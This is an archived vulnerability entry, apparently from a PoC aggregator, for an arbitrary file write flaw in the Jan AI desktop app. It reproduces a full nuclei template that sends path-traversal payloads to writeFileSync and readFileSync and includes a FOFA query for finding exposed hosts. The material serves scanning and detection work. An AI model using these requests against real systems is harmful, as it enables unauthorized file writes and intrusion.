---
title: 'jan-file-upload: Jan - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: homebrew
product: Jan
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jan-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/6ts38gX71g-QNcN-i2uRNyKlc-1KY_3OLsiZQCkPqkflBoiFwJo2wSTy9MnI_vzn62ocFJcXhPVhnGLAGJAz
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jan-file-upload.yaml
- https://github.com/janhq/jan/issues/2872
- https://www.miggo.io/vulnerability-database/cve/CVE-2024-36858
- https://labs.snyk.io/resources/in-localhost-we-trust-exploring-vulnerabilities-in-cortex-cpp-jans-ai-engine/
- https://www.securityweek.com/vulnerabilities-expose-jan-ai-systems-to-remote-manipulation/
---

# jan-file-upload: Jan - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6ts38gX71g-QNcN-i2uRNyKlc-1KY_3OLsiZQCkPqkflBoiFwJo2wSTy9MnI_vzn62ocFJcXhPVhnGLAGJAz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jan
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jan's API interface writeFileSync and appendFileSync does not filter parameters, resulting in an arbitrary file upload vulnerability.

## PoC

```yaml
id: jan-file-upload

info:
  name: Jan - Arbitrary File Upload
  author: pussycat0x
  severity: high
  description: |
    Jan's API interface writeFileSync and appendFileSync does not filter parameters, resulting in an arbitrary file upload vulnerability.
  reference:
    - https://github.com/wy876/POC/blob/main/Jan%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
    - https://github.com/HackAllSec/CVEs/blob/81e63ae5caae40be47905adae601e0c2f480190b/Jan%20Arbitrary%20File%20Upload%20vulnerability/README.md
  metadata:
    fofa-query: icon_hash="-165268926"
    max-request: 2
  tags: jan,intrusive,file-upload,vuln

variables:
  string: "{{to_lower(rand_base(5))}}"

http:
  - raw:
      - |
        POST /v1/app/writeFileSync HTTP/1.1
        Host: {{Hostname}}
        contentType: application/json
        Content-Type: text/plain;charset=UTF-8
        Origin: {{RootURL}}

        ["/../../../../../tmp/{{string}}.txt","{{randstr}}"]

      - |
        POST /v1/app/readFileSync HTTP/1.1
        Host: {{Hostname}}
        contentType: application/json
        Content-Type: text/plain;charset=UTF-8
        Origin: {{RootURL}}

        ["file:/../../../../../tmp/{{string}}.txt","utf-8"]

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{randstr}}'

      - type: word
        part: content_type_2
        words:
          - 'text/plain'
# digest: 490a0046304402200388d414e7f3a5a280a9ca8026836c64c26e6f873f148fb00cf4af5b6793a35102202559ac1856d70649d06b4caa23c6c427a0e8404c7f9c86b25ff6067c46e44c8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jan-file-upload-jan-arbitrary-file-upload.yaml`](../../pocs/2025/2025_jan-file-upload-jan-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jan-file-upload.yaml
- https://github.com/janhq/jan/issues/2872
- https://www.miggo.io/vulnerability-database/cve/CVE-2024-36858
- https://labs.snyk.io/resources/in-localhost-we-trust-exploring-vulnerabilities-in-cortex-cpp-jans-ai-engine/
- https://www.securityweek.com/vulnerabilities-expose-jan-ai-systems-to-remote-manipulation/
